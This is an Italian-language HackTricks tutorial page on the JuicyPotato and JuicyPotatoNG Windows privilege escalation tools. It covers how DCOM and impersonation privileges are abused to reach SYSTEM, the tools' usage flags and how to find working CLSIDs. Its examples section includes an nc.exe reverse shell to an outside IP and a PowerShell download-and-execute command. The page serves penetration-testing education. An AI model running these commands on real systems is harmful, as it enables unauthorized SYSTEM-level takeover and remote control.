# JuicyPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING] > JuicyPotato è obsoleto. In genere funziona fino a Windows 10 1803 / Windows Server 2016. Le modifiche introdotte da Microsoft a partire da Windows 10 1809 / Server 2019 hanno compromesso la tecnica originale. Per queste versioni e quelle successive, si possono usare alternative moderne come PrintSpoofer, RoguePotato, SharpEfsPotato/EfsPotato, GodPotato e altre. Per le opzioni e le istruzioni aggiornate, consulta la pagina seguente.

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## Juicy Potato (sfruttamento dei privilegi di tipo golden) <a href="#juicy-potato-abusing-the-golden-privileges" id="juicy-potato-abusing-the-golden-privileges"></a>

_Una versione potenziata di_ [_RottenPotatoNG_](https://github.com/breenmachine/RottenPotatoNG)_, con un po' di succo, ovvero **un altro strumento di escalation dei privilegi locali, dagli account dei servizi Windows a NT AUTHORITY\SYSTEM**_<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="you-can-download-juicypotato-from-httpsciappveyorcomprojectohpejuicy-potatobuildartifacts"></span>Puoi scaricare juicypotato da [https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts](https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts)

### <span class="translation-source-anchor" id="compatibility-quick-notes"></span>Note rapide sulla compatibilità

- Funziona in modo affidabile fino a Windows 10 1803 e Windows Server 2016 quando il contesto corrente dispone di SeImpersonatePrivilege o SeAssignPrimaryTokenPrivilege.
- È stato reso inefficace dalle misure di sicurezza introdotte da Microsoft in Windows 10 1809 / Windows Server 2019 e versioni successive. Per queste versioni, preferisci le alternative collegate sopra.

### Riepilogo <a href="#summary" id="summary"></a>

[**Dal file Readme di Juicy Potato**](https://github.com/ohpe/juicy-potato/blob/master/README.md)**:**<sup>[[1]](#references)</sup>

[RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) e le sue [varianti](https://github.com/decoder-it/lonelypotato) sfruttano la catena di escalation dei privilegi basata su [`BITS`](<https://msdn.microsoft.com/en-us/library/windows/desktop/bb968799(v=vs.85).aspx>) [servizio](https://github.com/breenmachine/RottenPotatoNG/blob/4eefb0dd89decb9763f2bf52c7a067440a9ec1f0/RottenPotatoEXE/MSFRottenPotato/MSFRottenPotato.cpp#L126) con il listener MiTM in ascolto su `127.0.0.1:6666` e quando si dispone dei privilegi `SeImpersonate` o `SeAssignPrimaryToken`. Durante l'analisi di una build di Windows abbiamo trovato una configurazione in cui `BITS` era stato disabilitato intenzionalmente e la porta `6666` era già occupata.

Abbiamo deciso di armare [RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG): **date il benvenuto a Juicy Potato**.

> Per la teoria, consulta [Rotten Potato - Escalation dei privilegi dagli account di servizio a SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/) e segui la catena di collegamenti e riferimenti.<sup>[[4]](#references)</sup>

Oltre a `BITS`, è possibile sfruttare diversi server COM. È sufficiente che:

1. siano istanziabili dall'utente corrente, normalmente un «utente del servizio» con privilegi di impersonificazione
2. implementino l'interfaccia `IMarshal`
3. vengano eseguiti come utente con privilegi elevati (SYSTEM, Administrator, …)

Dopo alcuni test, abbiamo ottenuto e verificato un ampio elenco di [CLSID interessanti](http://ohpe.it/juicy-potato/CLSID/) su diverse versioni di Windows.

### Dettagli succosi <a href="#juicy-details" id="juicy-details"></a>

JuicyPotato ti consente di:<sup>[[1]](#references)</sup>

- **CLSID di destinazione** _scegli qualsiasi CLSID desideri._ [_Qui_](http://ohpe.it/juicy-potato/CLSID/) _puoi trovare l’elenco organizzato per sistema operativo._
- **Porta di ascolto COM** _definisci la porta di ascolto COM che preferisci (anziché quella codificata in modo fisso, 6666, usata per il marshalling)_
- **Indirizzo IP di ascolto COM** _associa il server a qualsiasi IP_
- **Modalità di creazione del processo** _in base ai privilegi dell’utente impersonato, puoi scegliere tra:_
  - `CreateProcessWithToken` (richiede `SeImpersonate`)
  - `CreateProcessAsUser` (richiede `SeAssignPrimaryToken`)
  - `both`
- **Processo da avviare** _avvia un eseguibile o uno script se lo sfruttamento ha esito positivo_
- **Argomenti del processo** _personalizza gli argomenti del processo avviato_
- **Indirizzo del server RPC** _per un approccio furtivo, puoi autenticarti presso un server RPC esterno_
- **Porta del server RPC** _utile se vuoi autenticarti presso un server esterno e il firewall blocca la porta `135`…_
- **Modalità TEST** _principalmente a scopo di test, ad esempio per verificare i CLSID. Crea il DCOM e stampa l’utente del token. Vedi_ [_qui per i test_](http://ohpe.it/juicy-potato/Test/)

### Utilizzo <a href="#usage" id="usage"></a>

```
T:\>JuicyPotato.exe
JuicyPotato v0.1

Mandatory args:
-t createprocess call: <t> CreateProcessWithTokenW, <u> CreateProcessAsUser, <*> try both
-p <program>: program to launch
-l <port>: COM server listen port


Optional args:
-m <ip>: COM server listen address (default 127.0.0.1)
-a <argument>: command line argument to pass to program (default NULL)
-k <ip>: RPC server ip address (default 127.0.0.1)
-n <port>: RPC server listen port (default 135)
```

### Considerazioni finali <a href="#final-thoughts" id="final-thoughts"></a>

[**Dal file Readme di juicy-potato**](https://github.com/ohpe/juicy-potato/blob/master/README.md#final-thoughts)**:**<sup>[[1]](#references)</sup>

Se l’utente dispone dei privilegi `SeImpersonate` o `SeAssignPrimaryToken`, allora sei **SYSTEM**.

È praticamente impossibile impedire l’abuso di tutti questi server COM. Potresti pensare di modificare le autorizzazioni di questi oggetti tramite `DCOMCNFG`, ma buona fortuna: sarà una sfida.

La soluzione effettiva consiste nel proteggere gli account e le applicazioni sensibili eseguite con gli account `* SERVICE`. Arrestare `DCOM` impedirebbe certamente questo exploit, ma potrebbe avere un impatto grave sul sistema operativo sottostante.

Da: [http://ohpe.it/juicy-potato/](http://ohpe.it/juicy-potato/)<sup>[[3]](#references)</sup>

## JuicyPotatoNG (2022+)

JuicyPotatoNG reintroduce un’escalation locale dei privilegi in stile JuicyPotato sui moderni sistemi Windows, combinando:<sup>[[2]](#references)</sup>
- La risoluzione DCOM OXID verso un server RPC locale su una porta scelta, evitando il vecchio listener con indirizzo codificato 127.0.0.1:6666.
- Un hook SSPI per acquisire e impersonare l’autenticazione SYSTEM in ingresso senza richiedere RpcImpersonateClient, che consente anche di usare CreateProcessAsUser quando è presente solo SeAssignPrimaryTokenPrivilege.
- Tecniche per soddisfare i vincoli di attivazione DCOM (ad es., il precedente requisito del gruppo INTERACTIVE quando si puntava alle classi PrintNotify / ActiveX Installer Service).

Note importanti (comportamento variabile tra le build):<sup>[[2]](#references)</sup>
- Settembre 2022: la tecnica iniziale funzionava sui sistemi Windows 10/11 e Server supportati usando il «trucco INTERACTIVE».
- Aggiornamento di gennaio 2023 degli autori: in seguito Microsoft ha bloccato il trucco INTERACTIVE. Un CLSID diverso ({A9819296-E5B3-4E67-8226-5E72CE9E1FB7}) ripristina lo sfruttamento, ma, secondo il loro post, solo su Windows 11 / Server 2022.

Uso di base (ulteriori flag nella guida):

```
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"  
# Useful helpers:  
#  -b  Bruteforce all CLSIDs (testing only; spawns many processes)  
#  -s  Scan for a COM port not filtered by Windows Defender Firewall  
#  -i  Interactive console (only with CreateProcessAsUser)
```

Se punti a Windows 10 1809 / Server 2019, dove JuicyPotato classico è stato corretto, preferisci le alternative collegate in alto (RoguePotato, PrintSpoofer, EfsPotato/GodPotato, ecc.). NG potrebbe essere adatto solo in determinate situazioni, a seconda della build e dello stato del servizio.

## <span class="translation-source-anchor" id="examples"></span>Esempi

Nota: visita [questa pagina](https://ohpe.it/juicy-potato/CLSID/) per un elenco di CLSID da provare.

### <span class="translation-source-anchor" id="get-a-ncexe-reverse-shell"></span>Ottieni una shell inversa con nc.exe

```
c:\Users\Public>JuicyPotato -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c c:\users\public\desktop\nc.exe -e cmd.exe 10.10.10.12 443" -t *

Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337
......
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK

c:\Users\Public>
```

### <span class="translation-source-anchor" id="powershell-rev"></span>Shell inversa di PowerShell

```
.\jp.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://10.10.14.3:8080/ipst.ps1')" -t *
```

### <span class="translation-source-anchor" id="launch-a-new-cmd-if-you-have-rdp-access"></span>Avvia una nuova finestra CMD (se hai accesso RDP)

![Shell inversa di PowerShell - Avvia una nuova finestra CMD (se hai accesso RDP): Avvia una nuova finestra CMD (se hai accesso RDP)](<../../images/image (300).png>)

## <span class="translation-source-anchor" id="clsid-problems"></span>Problemi con i CLSID

Spesso il CLSID predefinito usato da JuicyPotato **non funziona** e l'exploit fallisce. Di solito servono più tentativi per trovare un **CLSID funzionante**. Per ottenere un elenco di CLSID da provare per uno specifico sistema operativo, visita questa pagina:

- [https://ohpe.it/juicy-potato/CLSID/](https://ohpe.it/juicy-potato/CLSID/)

### <span class="translation-source-anchor" id="checking-clsids"></span>**Verifica dei CLSID**

Per prima cosa, ti serviranno alcuni eseguibili oltre a juicypotato.exe.

Scarica [Join-Object.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/utils/Join-Object.ps1) e caricalo nella sessione PS; quindi scarica ed esegui [GetCLSID.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/GetCLSID.ps1). Lo script creerà un elenco di possibili CLSID da testare.

Scarica quindi [test_clsid.bat ](https://github.com/ohpe/juicy-potato/blob/master/Test/test_clsid.bat)(modifica il percorso dell'elenco dei CLSID e quello dell'eseguibile juicypotato) ed eseguilo. Inizierà a provare ogni CLSID e **quando cambia il numero di porta, significa che il CLSID ha funzionato**.

**Verifica** i CLSID funzionanti **usando il parametro -c**

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [File README di Juicy Potato (ohpe/juicy-potato)](https://github.com/ohpe/juicy-potato/blob/master/README.md)
- [2] [Dare una seconda possibilità a JuicyPotato: JuicyPotatoNG (decoder.it)](https://decoder.cloud/2022/09/21/giving-juicypotato-a-second-chance-juicypotatong/)
- [3] [Pagina del progetto Juicy Potato (ohpe.it)](http://ohpe.it/juicy-potato/)
- [4] [Rotten Potato - Escalation dei privilegi dagli account di servizio a SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)

{{#include ../../banners/hacktricks-training.md}}
